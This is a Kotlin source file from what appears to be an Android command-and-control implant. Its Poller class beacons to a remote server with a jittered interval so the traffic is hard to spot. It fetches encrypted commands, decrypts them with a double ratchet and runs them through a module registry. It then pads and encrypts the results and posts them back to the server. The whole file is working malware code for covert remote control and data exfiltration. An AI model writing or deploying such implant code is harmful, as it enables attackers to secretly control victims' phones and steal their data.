package com.c2.implant.net

import android.util.Log
import com.c2.implant.core.*
import com.c2.implant.modules.ModuleRegistry
import kotlinx.serialization.json.*
import java.util.concurrent.atomic.AtomicBoolean
import kotlin.math.max
import kotlin.random.Random

class Poller(
    private val cfg: ImplantConfig,
    private val routes: RouteDeriver,
    private val http: HttpClient,
    private val ratchet: DoubleRatchet?,
    private val registry: ModuleRegistry,
) {
    private val running = AtomicBoolean(false)

    @Volatile var beaconInterval: Int = cfg.beaconMin
    private val json = Json { ignoreUnknownKeys = true }

    fun start() {
        if (!running.compareAndSet(false, true)) return
        Thread { loop() }.apply {
            isDaemon = true; name = "poller"
        }.start()
    }

    fun stop() { running.set(false) }

    private fun loop() {
        while (running.get()) {
            try {
                val data = poll()
                if (data != null) handle(data)
            } catch (t: Throwable) {
                Log.w("poller", "cycle failed: ${t.message}")
            }
            val jitter = (beaconInterval * cfg.jitterPct).toInt()
            val sleep = Random.nextInt(
                max(1, beaconInterval - jitter),
                beaconInterval + jitter
            )
            try { Thread.sleep(sleep * 1000L) }
            catch (_: InterruptedException) {}
        }
    }

    private fun poll(): JsonObject? {
        val resp = http.get("poll")
        if (!resp.isSuccessful) return null
        val body = resp.body?.string() ?: return null
        return json.parseToJsonElement(body).jsonObject
    }

    private fun handle(data: JsonObject) {
        val cmdToken = data["cmd"]?.jsonPrimitive?.contentOrNull ?: return
        val deliveryId = data["delivery_id"]?.jsonPrimitive?.content ?: return
        val commandId = data["command_id"]?.jsonPrimitive?.content ?: return
        val ratchetSeq = data["ratchet_seq"]?.jsonPrimitive?.intOrNull ?: 0
        data["beacon_interval"]?.jsonPrimitive?.intOrNull
            ?.let { beaconInterval = it }

        val plaintext = decryptCommand(cmdToken, deliveryId, commandId)
            ?: return
        val result = kotlinx.coroutines.runBlocking {
            registry.dispatch(plaintext)
        }
        val resultToken = encryptResult(result, deliveryId, commandId)
        ack(deliveryId, commandId, ratchetSeq, resultToken)
    }

    private fun decryptCommand(token: String, deliveryId: String,
                               commandId: String): String? {
        val aad = "${cfg.deviceId}|cmd|$deliveryId:$commandId".toByteArray()
        val pt = ratchet?.decrypt(token, aad) ?: return null
        return pt.decodeToString()
    }

    private fun encryptResult(result: String, deliveryId: String,
                              commandId: String): String {
        val aad = "${cfg.deviceId}|ack|$deliveryId:$commandId".toByteArray()
        val token = ratchet?.encrypt(result.toByteArray(), aad)
            ?: CryptoLayer.b64(result.toByteArray())
        return pad(token)
    }

    private fun pad(token: String): String {
        val raw = CryptoLayer.b64d(token)
        val pad = (cfg.padAlignment - raw.size % cfg.padAlignment) %
            cfg.padAlignment
        if (pad == 0) return token
        val padded = raw + ByteArray(pad) { pad.toByte() }
        return CryptoLayer.b64(padded)
    }

    private fun ack(deliveryId: String, commandId: String,
                    ratchetSeq: Int, result: String) {
        val payload = buildJsonObject {
            put("delivery_id", deliveryId)
            put("command_id", commandId)
            put("result_status", "ok")
            put("result", result)
            put("ratchet_seq", ratchetSeq)
        }.toString().toByteArray()
        try { http.post("ack", payload).close() }
        catch (_: Exception) {}
    }
}
